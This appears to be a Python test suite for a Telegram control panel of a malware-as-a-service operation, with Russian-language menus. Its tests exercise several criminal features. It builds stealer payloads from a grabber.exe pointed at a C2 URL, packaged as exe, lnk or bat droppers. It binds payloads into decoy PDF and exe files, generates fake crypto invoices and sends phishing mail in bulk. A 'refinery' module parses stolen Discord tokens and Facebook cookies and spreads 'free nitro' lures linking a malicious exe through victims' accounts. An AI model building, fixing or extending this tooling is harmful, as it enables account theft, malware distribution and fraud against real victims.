"""Feeds real aiogram updates through the routers with a fake bot.

Covers the reported crash (main screen is a photo, `edit_text` fails), the
branding flow (name, bio, avatar upload, reset), the join-request gate end to
end, plus the full build and merge flows, so a handler regression fails here
before it fails in Telegram.
"""

from __future__ import annotations

import asyncio
import io
import sys
import tempfile
from datetime import datetime, timezone
from pathlib import Path

from aiogram import Bot, Dispatcher
from aiogram.exceptions import TelegramBadRequest
from aiogram.fsm.storage.memory import MemoryStorage
from aiogram.methods import (
    AnswerCallbackQuery,
    EditMessageCaption,
    EditMessageText,
    SendDocument,
    SendMessage,
    SendPhoto,
)
from aiogram.types import (
    CallbackQuery,
    Chat,
    Document,
    Message,
    PhotoSize,
    Update,
    User,
)

sys.path.insert(0, str(Path(__file__).resolve().parent))

from bot import handlers  # noqa: E402
from bot.config import Settings  # noqa: E402
from bot.db import APPROVED, PENDING, REJECTED, Database  # noqa: E402
from bot.middleware import AccessMiddleware  # noqa: E402
from bot.services import netcheck  # noqa: E402

calls: list[str] = []


class FakeBot(Bot):
    def __init__(self) -> None:
        super().__init__(token="123456789:AAFakeTokenForOfflineDispatcherTestOnly")
        self.payload = b"%PDF-1.4 fake document body" * 32
        self.texts: list[str] = []
        self.sent: list[tuple[int, str]] = []
        self.markups: list = []
        self.delivered_to: list[int] = []

    async def download(self, file, destination=None, **kwargs):  # noqa: ANN001, D401
        payload = self.payload
        if destination is None:
            return io.BytesIO(payload)
        target = Path(destination)
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_bytes(payload)
        return target

    async def __call__(self, method, request_timeout=None):  # noqa: ANN001, D401
        calls.append(type(method).__name__)
        self.texts.append(
            getattr(method, "text", None) or getattr(method, "caption", None) or ""
        )
        self.markups.append(getattr(method, "reply_markup", None))

        # Mirrors Telegram: editing text on a caption-only message is refused.
        if isinstance(method, EditMessageText):
            raise TelegramBadRequest(
                method=method, message="there is no text in the message to edit"
            )

        if isinstance(method, SendMessage):
            self.sent.append((method.chat_id, method.text or ""))
            self.delivered_to.append(int(method.chat_id))
            return self._message(method.text or "")

        if isinstance(method, (EditMessageCaption,)):
            return self._message(getattr(method, "text", None) or method.caption or "")

        if isinstance(method, AnswerCallbackQuery):
            return True

        if isinstance(method, (SendDocument, SendPhoto)):
            self.delivered_to.append(int(method.chat_id))
            return self._message(method.caption or "")

        return True

    def _message(self, text: str) -> Message:
        message = Message.model_construct(
            message_id=1,
            date=datetime.now(timezone.utc),
            chat=Chat(id=1, type="private"),
            text=text,
        )
        return message.as_(self)


def photo_message(bot: Bot, user_id: int = 1) -> Message:
    message = Message.model_construct(
        message_id=1,
        date=datetime.now(timezone.utc),
        chat=Chat(id=user_id, type="private"),
        from_user=User(id=user_id, is_bot=False, first_name="olivia"),
        photo=[PhotoSize(file_id="f", file_unique_id="u", width=100, height=100)],
        caption="<b>Панель управления</b>",
    )
    return message.as_(bot)


def bot_text_message(bot: Bot) -> Message:
    """A message the bot itself sent — the only kind Telegram lets it edit."""
    message = Message.model_construct(
        message_id=8,
        date=datetime.now(timezone.utc),
        chat=Chat(id=1, type="private"),
        from_user=User(id=999, is_bot=True, first_name="panel"),
        text="<b>Логи</b>",
    )
    return message.as_(bot)


def callback(bot: Bot, data: str, message: Message, user_id: int = 1) -> Update:
    query = CallbackQuery.model_construct(
        id="cb1",
        from_user=User(id=user_id, is_bot=False, first_name="olivia"),
        chat_instance="ci",
        message=message,
        data=data,
    )
    return Update.model_construct(update_id=1, callback_query=query.as_(bot))


def text_update(bot: Bot, text: str, user_id: int = 1) -> Update:
    message = Message.model_construct(
        message_id=2,
        date=datetime.now(timezone.utc),
        chat=Chat(id=user_id, type="private"),
        from_user=User(id=user_id, is_bot=False, first_name="olivia"),
        text=text,
    )
    return Update.model_construct(update_id=2, message=message.as_(bot))


def document_update(
    bot: Bot,
    name: str = "invoice.pdf",
    mime: str = "application/pdf",
    size: int = 1024,
) -> Update:
    message = Message.model_construct(
        message_id=3,
        date=datetime.now(timezone.utc),
        chat=Chat(id=1, type="private"),
        from_user=User(id=1, is_bot=False, first_name="olivia"),
        document=Document(
            file_id="doc1",
            file_unique_id="docu1",
            file_name=name,
            mime_type=mime,
            file_size=size,
        ),
    )
    return Update.model_construct(update_id=3, message=message.as_(bot))


def photo_update(bot: Bot, size: int = 4096) -> Update:
    message = Message.model_construct(
        message_id=4,
        date=datetime.now(timezone.utc),
        chat=Chat(id=1, type="private"),
        from_user=User(id=1, is_bot=False, first_name="olivia"),
        photo=[
            PhotoSize(
                file_id="ph1", file_unique_id="phu1", width=64, height=64, file_size=size
            )
        ],
    )
    return Update.model_construct(update_id=4, message=message.as_(bot))


def make_settings(tmp: Path, open_access: bool = False) -> Settings:
    settings = Settings(
        bot_token="123456789:AAFakeTokenForOfflineDispatcherTestOnly",
        admin_ids=(1,),
        db_path=tmp / "d.db",
        work_dir=tmp,
        builds_dir=tmp / "b",
        uploads_dir=tmp / "u",
        assets_dir=tmp / "a",
        backups_dir=tmp / "bak",
        grabber_exe=tmp / "g.exe",
        stub_exe=tmp / "s.exe",
        c2_public_url="http://127.0.0.1:8080",
        c2_redirect_secret="",
        server_host="127.0.0.1",
        server_port=8099,
        api_secret="k" * 32,
        open_access=open_access,
    )
    for directory in (
        settings.builds_dir,
        settings.uploads_dir,
        settings.assets_dir,
        settings.backups_dir,
    ):
        directory.mkdir(parents=True, exist_ok=True)

    root = Path(__file__).resolve().parent.parent
    candidates = (
        root / "stealer/build/Release/grabber.exe",
        root / "stealer/build/grabber.exe",
        Path(__file__).resolve().parent / "payload/grabber.exe",
    )
    real_grabber = next((p for p in candidates if p.is_file()), None)
    settings.grabber_exe.write_bytes(
        real_grabber.read_bytes() if real_grabber else b"MZ" + b"\x00" * 4096
    )
    real_stub = Path(__file__).resolve().parent / "payload/stub.exe"
    settings.stub_exe.write_bytes(
        real_stub.read_bytes() if real_stub.is_file() else b"MZ" + b"\x11" * 1024
    )
    return settings


async def run_flow(bot: FakeBot, dp: Dispatcher, db: Database, settings: Settings) -> None:
    async def endpoint_ok(*args, **kwargs):  # noqa: ANN002, ANN003
        # Offline tests have no listener on C2_PUBLIC_URL; the build flow is
        # what is under test here, not the network probe.
        return {"issue": "", "status": 200, "panel": netcheck.fingerprint(settings.api_secret)}

    netcheck.check = endpoint_ok

    async def feed(update: Update) -> None:
        calls.clear()
        try:
            await dp.feed_update(bot, update, db=db, settings=settings)
        except Exception as exc:  # noqa: BLE001
            print(f"FAIL {type(exc).__name__}: {exc}")
            raise
        print(f"ok   {calls}")

    panel = photo_message(bot)

    print("-- меню на фото-сообщении --")
    for data in (
        "menu:merge",
        "menu:build",
        "menu:brand",
        "menu:logs",
        "menu:builds",
        "menu:access",
        "menu:mailer",
        "menu:main",
    ):
        await feed(callback(bot, data, panel))

    print("-- сборка: имя -> exe -> без иконки --")
    await feed(callback(bot, "build:new", panel))
    await feed(text_update(bot, "invoice_2026"))
    await feed(callback(bot, "build:fmt:exe", panel))
    await feed(callback(bot, "build:skipicon", panel))

    print("-- сборка: имя -> exe -> своя иконка --")
    from PIL import Image

    icon_buffer = io.BytesIO()
    Image.new("RGBA", (256, 256), (30, 140, 220, 255)).save(icon_buffer, format="PNG")
    bot.payload = icon_buffer.getvalue()

    await feed(callback(bot, "build:new", panel))
    await feed(text_update(bot, "crypto_wallet"))
    await feed(callback(bot, "build:fmt:exe", panel))
    await feed(document_update(bot, "avatar.png", "image/png"))

    builds = await db.list_builds(1, 5)
    assert builds, "build was not stored"
    print("stored build:", builds[0]["name"], builds[0]["exe_path"])
    assert Path(builds[0]["exe_path"]).exists(), "exe missing on disk"

    print("-- сборка: имя -> lnk -> без иконки --")
    await feed(callback(bot, "build:new", panel))
    await feed(text_update(bot, "shortcut"))
    await feed(callback(bot, "build:fmt:lnk", panel))
    await feed(callback(bot, "build:skipicon", panel))
    lnk_builds = await db.list_builds(1, 10)
    lnk_row = next((row for row in lnk_builds if row["name"] == "shortcut"), None)
    assert lnk_row is not None, "lnk build was not stored"
    lnk_path = Path(lnk_row["exe_path"]).with_suffix(".lnk")
    assert lnk_path.is_file(), "lnk file missing on disk"

    print("-- сборка: имя -> bat (шаг иконки пропущен) --")
    await feed(callback(bot, "build:new", panel))
    await feed(text_update(bot, "launcher"))
    await feed(callback(bot, "build:fmt:bat", panel))
    bat_builds = await db.list_builds(1, 10)
    bat_row = next((row for row in bat_builds if row["name"] == "launcher"), None)
    assert bat_row is not None, "bat build was not stored"
    bat_path = Path(bat_row["exe_path"]).with_suffix(".bat")
    assert bat_path.is_file(), "bat file missing on disk"
    assert "/dl/" in bat_path.read_text(encoding="utf-8", errors="replace"), "bat lost /dl"

    print("-- изоляция: у второго пользователя пусто --")
    assert await db.list_builds(2, 5) == [], "builds leaked to another user"
    assert await db.recent_logs(2, 20) == [], "logs leaked to another user"
    stats_two = await db.stats(2)
    assert stats_two == {"builds": 0, "runs": 0, "uploads": 0}, stats_two
    stats_one = await db.stats(1)
    assert stats_one["builds"] >= 1, stats_one

    print("-- склейка: файл -> сборка -> формат PDF --")
    await feed(callback(bot, "merge:start", panel))
    await feed(document_update(bot))
    await feed(callback(bot, f"merge:pick:{builds[0]['id']}", panel))
    assert any("формат файла" in t for t in bot.texts), [
        t for t in bot.texts if "клейка" in t
    ]
    await feed(callback(bot, "merge:fmt:pdf", panel))

    bound = list(settings.builds_dir.glob("bound_*.pdf"))
    print("bound files:", [p.name for p in bound])
    assert bound, "merge produced no file"
    assert any("Склейка готова" in t for t in bot.texts), [
        t for t in bot.texts if "клейка" in t
    ]

    print("-- склейка: формат EXE --")
    await feed(callback(bot, "merge:start", panel))
    await feed(document_update(bot))
    await feed(callback(bot, f"merge:pick:{builds[0]['id']}", panel))
    await feed(callback(bot, "merge:fmt:exe", panel))
    exe_out = list(settings.builds_dir.glob("bound_*.exe"))
    assert exe_out, "merge exe produced no file"
    assert exe_out[-1].read_bytes()[:2] == b"MZ", "merge exe is not a PE"
    assert not list((settings.work_dir).glob("host_*")), "merge left a host copy"

    print("-- склейка: форматы LNK и BAT --")
    for fmt in ("lnk", "bat"):
        await feed(callback(bot, "merge:start", panel))
        await feed(document_update(bot))
        await feed(callback(bot, f"merge:pick:{builds[0]['id']}", panel))
        await feed(callback(bot, f"merge:fmt:{fmt}", panel))
        out = list(settings.builds_dir.glob(f"bound_*.{fmt}"))
        assert out, f"merge {fmt} produced no file"
        if fmt == "bat":
            body = out[-1].read_text(encoding="utf-8", errors="replace")
            assert "/dl/" in body, "merge bat lost /dl"
        served = [
            p
            for p in settings.builds_dir.glob("*.exe")
            if not p.name.startswith("bound_")
        ]
        assert served, f"merge {fmt} left no downloadable exe"
    assert len(list(settings.builds_dir.glob("*.exe"))) <= 8, "carrier exes leaked"
    assert not list(settings.work_dir.glob("host_*")), "merge left host copies"

    print("-- инвойс: визард с языком, карточка, копирование, удаление --")
    await feed(callback(bot, "inv:new", panel))
    await feed(text_update(bot, "500"))
    await feed(callback(bot, "inv:skip:sender", panel))
    await feed(callback(bot, "inv:skip:desc", panel))
    await feed(callback(bot, "inv:skip:card", panel))
    await feed(callback(bot, "inv:net:ethereum", panel))
    assert any("язык страницы" in t for t in bot.texts), bot.texts
    await feed(callback(bot, "inv:lang:ru", panel))
    assert any("кошелёк получателя" in t for t in bot.texts), bot.texts
    await feed(text_update(bot, "0x" + "1" * 40))
    assert any("Проверь чек" in t for t in bot.texts), bot.texts
    await feed(callback(bot, "inv:go", panel))
    invoice_rows = await db.list_checks(1, 5)
    assert invoice_rows, "invoice was not stored"
    created = invoice_rows[0]
    assert created["lang"] == "ru", created["lang"]
    assert created["sender"] == "Web Payee", created["sender"]
    created_markup = next(
        (m for m in reversed(bot.markups) if m is not None), None
    )
    assert created_markup is not None
    copy_buttons = [
        b
        for row in created_markup.inline_keyboard
        for b in row
        if getattr(b, "copy_text", None)
    ]
    assert copy_buttons, "invoice message has no copy button"
    assert created["id"] in (copy_buttons[0].copy_text.text or ""), copy_buttons

    await feed(callback(bot, f"inv:show:{created['id']}", panel))
    assert any("Visa ****" in t for t in bot.texts), [
        t for t in bot.texts if "Чек" in t
    ]
    await feed(callback(bot, f"inv:del:{created['id']}", panel))
    assert any("Удалить чек" in t for t in bot.texts), bot.texts
    await feed(callback(bot, f"inv:delok:{created['id']}", panel))
    assert await db.get_check(created["id"]) is None, "invoice was not deleted"
    assert await db.del_check(created["id"], 1) is False, "double delete passed"

    print("-- инвойс: пагинация списка --")
    for i in range(6):
        await db.add_check(
            f"pg{i:06d}", 1, 10.0 + i, "USDT", "ethereum", f"SYS-PG{i}",
            "0x" + "2" * 40, "0x" + "2" * 40, "en",
        )
    await feed(callback(bot, "inv:list", panel))
    assert any("страница 1/2" in t for t in bot.texts), [
        t for t in bot.texts if "Инвойс" in t
    ]
    await feed(callback(bot, "inv:page:2", panel))
    assert any("страница 2/2" in t for t in bot.texts), [
        t for t in bot.texts if "Инвойс" in t
    ]
    second = await db.list_checks(1, 5, offset=5)
    assert second, "second page is empty"

    print("-- мейлер: SMTP-аккаунт, тест, рассылка, история --")
    import bot.handlers.mailer as mailer_mod
    from bot.services.mailer import parse_recipients

    parsed = parse_recipients("A@X.com, b@x.com\na@x.com; bad@; c@sub.x.org")
    assert parsed == ["a@x.com", "b@x.com", "c@sub.x.org"], parsed

    sent_mail: list[tuple] = []

    def fake_send(account, to, subject, body, timeout=25.0):
        sent_mail.append((account["host"], to, subject, body))

    mailer_mod.send_one = fake_send

    await feed(callback(bot, "menu:mailer", panel))
    assert any("Мейлер" in t for t in bot.texts), bot.texts

    await feed(callback(bot, "mail:add", panel))
    await feed(callback(bot, "mail:prov:smtp", panel))
    await feed(text_update(bot, "smtp.example.com"))
    await feed(text_update(bot, "465"))
    await feed(text_update(bot, "bot@example.com"))
    await feed(text_update(bot, "app-pass"))
    await feed(callback(bot, "mail:secure:ssl", panel))
    await feed(callback(bot, "mail:skip:from", panel))
    await feed(callback(bot, "mail:skip:name", panel))
    accounts = await db.list_mail_accounts(1)
    assert accounts, "SMTP account was not stored"
    account = accounts[0]
    assert account["host"] == "smtp.example.com", account["host"]
    assert account["port"] == 465 and account["secure"] == "ssl"
    assert account["password"] == "app-pass"
    assert await db.list_mail_accounts(2) == [], "mail accounts leaked to another user"

    await feed(callback(bot, f"mail:test:{account['id']}", panel))
    assert sent_mail and sent_mail[-1][1] == "bot@example.com", sent_mail

    await feed(callback(bot, "mail:new", panel))
    await feed(callback(bot, f"mail:pick:{account['id']}", panel))
    await feed(text_update(bot, "Payment notice"))
    await feed(text_update(bot, "Hello, please review <invoice>."))
    await feed(text_update(bot, "a@x.com, b@x.com\na@x.com"))
    assert any("Проверь рассылку" in t for t in bot.texts), bot.texts
    await feed(callback(bot, "mail:go", panel))
    campaign_mail = sent_mail[1:]
    assert len(campaign_mail) == 2, campaign_mail
    assert {m[1] for m in campaign_mail} == {"a@x.com", "b@x.com"}
    assert all(m[2] == "Payment notice" for m in campaign_mail)
    history = await db.list_mail_campaigns(1, 5)
    assert history, "campaign not stored"
    assert history[0]["recipients"] == 2 and history[0]["sent"] == 2
    assert history[0]["failed"] == 0
    assert await db.list_mail_campaigns(2, 5) == [], "campaigns leaked"

    await feed(callback(bot, "mail:hist", panel))
    assert any("История рассылок" in t for t in bot.texts), bot.texts

    await feed(callback(bot, f"mail:acc:{account['id']}", panel))
    await feed(callback(bot, f"mail:accdel:{account['id']}", panel))
    assert await db.get_mail_account(account["id"], 1) is None, "account not deleted"

    print("-- мейлер: HTTP API Resend / Brevo --")
    import json
    from urllib.error import HTTPError

    from bot.services import mailer as mailer_svc

    api_requests: list[tuple] = []

    class FakeResponse:
        status = 200

        def __init__(self, body: bytes) -> None:
            self._body = body

        def read(self) -> bytes:
            return self._body

        def __enter__(self):
            return self

        def __exit__(self, *args):
            return False

    def fake_urlopen(req, timeout=25):  # noqa: ANN001
        api_requests.append(
            (
                req.full_url,
                {k.lower(): v for k, v in req.header_items()},
                json.loads(req.data.decode("utf-8")),
            )
        )
        if "resend" in req.full_url:
            return FakeResponse(b'{"id":"re_123"}')
        return FakeResponse(b'{"messageId":"<m@brevo>"}')

    mailer_svc.urlopen = fake_urlopen

    resend_acc = {
        "provider": "resend",
        "host": "api.resend.com",
        "port": 443,
        "secure": "https",
        "username": "no-reply@example.com",
        "password": "re_key_123",
        "from_email": "no-reply@example.com",
        "from_name": "Support",
    }
    mailer_svc.send_one(
        resend_acc, "user@example.com", "Hi", "line1\nline2 https://a.example"
    )
    url, headers, payload = api_requests[-1]
    assert url == "https://api.resend.com/emails", url
    assert headers.get("authorization") == "Bearer re_key_123", headers
    assert payload["from"] == "Support <no-reply@example.com>", payload
    assert payload["to"] == ["user@example.com"], payload
    assert payload["subject"] == "Hi"
    assert "line1\nline2" in payload["text"], payload
    assert '<a href="https://a.example">' in payload["html"], payload

    brevo_acc = {
        "provider": "brevo",
        "host": "api.brevo.com",
        "port": 443,
        "secure": "https",
        "username": "no-reply@example.com",
        "password": "xkeysib-123",
        "from_email": "no-reply@example.com",
        "from_name": "Billing",
    }
    mailer_svc.send_one(
        brevo_acc, "user@example.com", "Invoice", "pay https://pay.example/x"
    )
    url, headers, payload = api_requests[-1]
    assert url == "https://api.brevo.com/v3/smtp/email", url
    assert headers.get("api-key") == "xkeysib-123", headers
    assert payload["sender"] == {"email": "no-reply@example.com", "name": "Billing"}
    assert payload["to"] == [{"email": "user@example.com"}]
    assert payload["htmlContent"].startswith("<!doctype html>")
    assert "https://pay.example/x" in payload["textContent"]

    def fake_error(req, timeout=25):  # noqa: ANN001
        raise HTTPError(
            req.full_url,
            401,
            "Unauthorized",
            {},
            io.BytesIO(b'{"message":"Invalid API key"}'),
        )

    mailer_svc.urlopen = fake_error
    try:
        mailer_svc.send_one(resend_acc, "user@example.com", "Hi", "x")
        raise AssertionError("401 did not raise")
    except mailer_svc.MailError as exc:
        assert "401" in str(exc) and "Invalid API key" in str(exc), exc

    await feed(callback(bot, "mail:add", panel))
    await feed(callback(bot, "mail:prov:resend", panel))
    await feed(text_update(bot, "re_test_key"))
    await feed(text_update(bot, "sender@example.com"))
    await feed(callback(bot, "mail:skip:name", panel))
    api_accounts = await db.list_mail_accounts(1)
    api_acc = next((a for a in api_accounts if a["provider"] == "resend"), None)
    assert api_acc is not None, api_accounts
    assert api_acc["host"] == "api.resend.com" and api_acc["port"] == 443
    assert api_acc["password"] == "re_test_key"
    assert api_acc["from_email"] == "sender@example.com"
    assert api_acc["username"] == "sender@example.com"
    await feed(callback(bot, f"mail:acc:{api_acc['id']}", panel))
    assert any("Resend API" in t for t in bot.texts), bot.texts[-3:]
    await feed(callback(bot, f"mail:accdel:{api_acc['id']}", panel))
    assert await db.get_mail_account(api_acc["id"], 1) is None

    print("-- отрабочик: токены, куки Facebook/Discord, паста, рассылка --")
    import zipfile

    from bot.services import refinery as refinery_mod

    cookiejar = (
        "# Netscape HTTP Cookie File\n"
        ".facebook.com\tTRUE\t/\tTRUE\t0\tc_user\t10001\n"
        ".facebook.com\tTRUE\t/\tTRUE\t0\txs\tabc123\n"
        "#HttpOnly_.discord.com\tTRUE\t/\tTRUE\t0\t__Secure-token\tdtoken\n"
        ".example.com\tTRUE\t/\tFALSE\t0\tsid\tother\n"
    )
    tokens_report = (
        "discord login tokens\n\n"
        "--- 1 ---\n"
        "token: mfa.ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789\n"
        "state: valid\n"
        "login: -\n"
        "email: a@b.c\n"
        "--- 2 ---\n"
        "token: AaBbCcDdEeFfGgHhIiJjKkLlMm.GhIjKl.abcdefghijklmnopqrstuvwxyz0123456789\n"
        "state: valid\n"
        "login: alice\n"
    )
    archive = settings.uploads_dir / "refinery_test.zip"
    with zipfile.ZipFile(archive, "w") as bundle:
        bundle.writestr("stage/browsers/Chrome/Default/cookies.txt", cookiejar)
        bundle.writestr("stage/discord/tokens.txt", tokens_report)
    scan = refinery_mod.scan_archive(archive)
    assert len(scan["tokens"]) == 2, scan["tokens"]
    assert scan["token_meta"][scan["tokens"][1]]["login"] == "alice"
    assert len(scan["facebook"]) == 2 and scan["facebook"][0][1] == "c_user"
    assert {c[1] for c in scan["discord"]} == {"__Secure-token"}
    assert {c[1] for c in scan["others"]} == {"sid"}
    paste = refinery_mod.build_paste(scan, "HOST", "User", 1700000000, 0)
    assert "DISCORD TOKENS · 2" in paste and "c_user=10001" in paste, paste

    await db.set_setting("refinery_spread", "1")
    await db.set_setting("refinery_spread_text", "free nitro")
    await db.set_setting("refinery_spread_link", "https://example.com/x.exe")
    spread_calls: list[tuple] = []

    async def fake_spread(tokens, message, limit=20, delay=1.5):
        spread_calls.append((list(tokens), message, limit))
        return {
            "tokens": len(tokens),
            "alive": 1,
            "sent": 3,
            "failed": 1,
            "log": [("alice", 3, 1, "")],
        }

    bot.texts.clear()
    bot.sent.clear()
    result = await refinery_mod.process_upload(
        db,
        bot,
        settings,
        archive,
        log_id=77,
        owner=1,
        host="HOST",
        user="User",
        targets=[1],
        spread_fn=fake_spread,
    )
    assert result and result["tokens"] == 2 and result["facebook"] == 2, result
    assert spread_calls and "free nitro" in spread_calls[0][1], spread_calls
    assert "https://example.com/x.exe" in spread_calls[0][1], spread_calls
    assert 1 in result["delivered"]
    rows = await db.list_refinery(1, 5)
    assert rows and rows[0]["tokens"] == 2 and rows[0]["spread_sent"] == 3, rows
    assert rows[0]["spread_failed"] == 1 and rows[0]["discord_cookies"] == 1
    assert await db.list_refinery(2, 5) == [], "refinery rows leaked"
    await db.set_setting("refinery_spread", "0")

    print("-- брендинг: имя, описание, аватар --")
    await feed(callback(bot, "menu:brand", panel))
    await feed(callback(bot, "brand:name", panel))
    await feed(text_update(bot, "Panel <&> Co"))
    assert await db.get_setting("brand_name", "") == "Panel <&> Co"

    await feed(callback(bot, "menu:brand", panel))
    await feed(callback(bot, "brand:bio", panel))
    await feed(text_update(bot, "сборка и логи"))
    assert await db.get_setting("brand_bio", "") == "сборка и логи"

    await feed(callback(bot, "menu:brand", panel))
    await feed(callback(bot, "brand:avatar", panel))

    # A panorama with alpha: normalisation must flatten it and crop the ratio.
    avatar_buffer = io.BytesIO()
    Image.new("RGBA", (2400, 90), (10, 20, 30, 140)).save(avatar_buffer, format="PNG")
    bot.payload = avatar_buffer.getvalue()
    await feed(photo_update(bot))
    assert "SendPhoto" in calls, calls

    avatar = settings.assets_dir / "avatar.jpg"
    assert avatar.is_file(), "avatar was not stored"
    assert avatar.read_bytes()[:2] == b"\xff\xd8", "avatar is not a normalised JPEG"

    print("-- главный экран: баннер вместо текста --")
    await feed(callback(bot, "menu:main", bot_text_message(bot)))
    assert "SendPhoto" in calls, calls
    assert any("&amp;" in text for text in bot.texts), bot.texts

    print("-- брендинг: экран показывает сам баннер --")
    await feed(callback(bot, "menu:brand", bot_text_message(bot)))
    assert "SendPhoto" in calls, calls

    print("-- фото сбрасывается кнопкой --")
    await feed(callback(bot, "brand:reset", bot_text_message(bot)))
    assert not avatar.exists(), "reset left the banner on disk"

    print("-- заявка: stranger закрыт, админ одобряет --")
    stranger_panel = photo_message(bot, user_id=2)
    await feed(text_update(bot, "/start", user_id=2))
    assert await db.access_status(2) is None, "a bare /start must not approve anyone"
    assert not any(call == "SendPhoto" for call in calls), calls

    # The requirement, locked down: one screen, one button, nothing else.
    intro = bot.markups[-1]
    assert intro is not None, "the request screen had no keyboard"
    assert len(intro.inline_keyboard) == 1, intro.inline_keyboard
    assert len(intro.inline_keyboard[0]) == 1, intro.inline_keyboard
    # Premium emoji are moved into the button's icon slot, so `text` is the
    # bare label while `icon_custom_emoji_id` carries the glyph.
    assert intro.inline_keyboard[0][0].text == "Подать заявку"
    assert intro.inline_keyboard[0][0].icon_custom_emoji_id
    assert intro.inline_keyboard[0][0].callback_data == "access:request"

    await feed(callback(bot, "access:request", stranger_panel, user_id=2))
    assert await db.access_status(2) == PENDING, await db.access_status(2)

    # Every admin got a card naming the applicant, with its decision buttons.
    cards = [
        m
        for m in bot.markups
        if m is not None
        and any(
            getattr(b, "callback_data", "") == "access:approve:2"
            for row in m.inline_keyboard
            for b in row
        )
    ]
    assert cards, "admins got no approval card"
    buttons = [b for row in cards[-1].inline_keyboard for b in row]
    assert [b.text for b in buttons] == ["Принять", "Под проценты", "Отклонить"], [
        b.text for b in buttons
    ]
    admin_texts = [text for chat, text in bot.sent if chat == 1]
    assert any("olivia" in text and "2" in text for text in admin_texts), admin_texts
    assert any("tg://user?id=2" in text for text in admin_texts), "no profile link"

    # Pressing the same stale button again must not re-spam the admins.
    before = len(admin_texts)
    await feed(callback(bot, "access:request", stranger_panel, user_id=2))
    assert len([t for c, t in bot.sent if c == 1]) == before, "request re-sent to admins"

    # Strangers cannot reach the panel while the request is pending.
    calls.clear()
    await dp.feed_update(bot, callback(bot, "menu:build", stranger_panel, user_id=2),
                         db=db, settings=settings)
    assert calls == ["AnswerCallbackQuery"], calls

    await feed(callback(bot, "menu:access", panel))
    await feed(callback(bot, "access:card:2", panel))
    bot.delivered_to.clear()
    bot.texts.clear()
    await feed(callback(bot, "access:approve:2", panel))
    assert await db.access_status(2) == APPROVED, await db.access_status(2)
    # Approval must open the door with the panel already in the chat.
    assert 2 in bot.delivered_to, bot.delivered_to
    assert any("сборок" in text for text in bot.texts if text), [
        t[:60] for t in bot.texts if t
    ]

    print("-- одобренный видит панель --")
    await feed(callback(bot, "menu:main", stranger_panel, user_id=2))
    # The screen renders (text or banner) — not silently swallowed.
    assert "AnswerCallbackQuery" in calls, calls
    assert {"SendMessage", "SendPhoto", "EditMessageCaption"} & set(calls), calls
    assert await db.stats(2) == {"builds": 0, "runs": 0, "uploads": 0}

    print("-- отрабочик: экран, тумблеры, текст/ссылка/лимит --")
    bot.texts.clear()
    await feed(callback(bot, "menu:refinery", panel, user_id=1))
    assert any("Авто-отрабочик" in t for t in bot.texts), bot.texts
    await feed(callback(bot, "ref:toggle:enabled", panel))
    assert await db.get_setting("refinery_enabled", "1") == "0"
    await feed(callback(bot, "ref:toggle:enabled", panel))
    assert await db.get_setting("refinery_enabled", "1") == "1"
    await feed(callback(bot, "ref:toggle:spread", panel))
    assert await db.get_setting("refinery_spread", "0") == "1"
    await feed(callback(bot, "ref:toggle:spread", panel))
    assert await db.get_setting("refinery_spread", "0") == "0"
    await feed(callback(bot, "ref:text", panel))
    await feed(text_update(bot, "новый текст"))
    assert await db.get_setting("refinery_spread_text", "") == "новый текст"
    await feed(callback(bot, "ref:link", panel))
    await feed(text_update(bot, "not-a-url"))
    assert (
        await db.get_setting("refinery_spread_link", "")
        == "https://example.com/x.exe"
    ), await db.get_setting("refinery_spread_link", "")
    await feed(text_update(bot, "https://evil.example/p.exe"))
    assert (
        await db.get_setting("refinery_spread_link", "")
        == "https://evil.example/p.exe"
    )
    await feed(callback(bot, "ref:limit", panel))
    await feed(text_update(bot, "999"))
    assert await db.get_setting("refinery_spread_limit", "20") == "20"
    await feed(text_update(bot, "35"))
    assert await db.get_setting("refinery_spread_limit", "20") == "35"

    bot.texts.clear()
    await feed(callback(bot, "menu:refinery", stranger_panel, user_id=2))
    assert not any("Авто-отрабочик" in t for t in bot.texts), "refinery opened to non-admin"
    await feed(callback(bot, "ref:toggle:enabled", panel, user_id=2))

    print("-- мейлер: общий пул админа, воркер шлёт со своих рук, но не добавляет --")
    shared_id = await db.add_mail_account(
        1, "smtp.shared.test", 465, "ssl", "shared@example.com", "pw", "", ""
    )
    bot.texts.clear()
    bot.markups.clear()
    await feed(callback(bot, "menu:mailer", stranger_panel, user_id=2))
    assert any("Мейлер" in t for t in bot.texts), bot.texts
    worker_menu = next((m for m in reversed(bot.markups) if m is not None), None)
    worker_cbs = [
        b.callback_data for row in worker_menu.inline_keyboard for b in row
    ]
    assert "mail:new" in worker_cbs, worker_cbs
    assert "mail:add" not in worker_cbs, "worker got the add-account button"

    sent_before = len(sent_mail)
    await feed(callback(bot, "mail:add", stranger_panel, user_id=2))
    await feed(callback(bot, "mail:prov:smtp", stranger_panel, user_id=2))
    assert any("почты добавляет" in t for t in bot.texts), bot.texts
    await feed(callback(bot, f"mail:test:{shared_id}", stranger_panel, user_id=2))
    assert len(sent_mail) == sent_before, "worker triggered a test letter"
    await feed(callback(bot, f"mail:accdel:{shared_id}", stranger_panel, user_id=2))
    assert await db.get_mail_account(shared_id, 1) is not None, "worker deleted admin account"

    bot.markups.clear()
    await feed(callback(bot, f"mail:acc:{shared_id}", stranger_panel, user_id=2))
    card = next((m for m in reversed(bot.markups) if m is not None), None)
    card_cbs = [b.callback_data for row in card.inline_keyboard for b in row]
    assert f"mail:test:{shared_id}" not in card_cbs, card_cbs
    assert f"mail:accdel:{shared_id}" not in card_cbs, card_cbs

    await feed(callback(bot, "mail:new", stranger_panel, user_id=2))
    await feed(callback(bot, f"mail:pick:{shared_id}", stranger_panel, user_id=2))
    await feed(text_update(bot, "Worker notice", user_id=2))
    await feed(text_update(bot, "Hello from a worker.", user_id=2))
    await feed(text_update(bot, "c@x.com, d@x.com", user_id=2))
    await feed(callback(bot, "mail:go", stranger_panel, user_id=2))
    sent_worker = sent_mail[sent_before:]
    assert len(sent_worker) == 2, sent_worker
    assert all(m[0] == "smtp.shared.test" for m in sent_worker)
    assert {m[1] for m in sent_worker} == {"c@x.com", "d@x.com"}
    worker_hist = await db.list_mail_campaigns(2, 5)
    assert worker_hist and worker_hist[0]["sent"] == 2, worker_hist

    await feed(callback(bot, f"mail:accdel:{shared_id}", panel, user_id=1))
    assert await db.get_mail_account(shared_id, 1) is None
    bot.texts.clear()
    await feed(callback(bot, "menu:mailer", stranger_panel, user_id=2))
    assert any("попроси админа" in t for t in bot.texts), bot.texts
    await feed(callback(bot, "mail:new", stranger_panel, user_id=2))
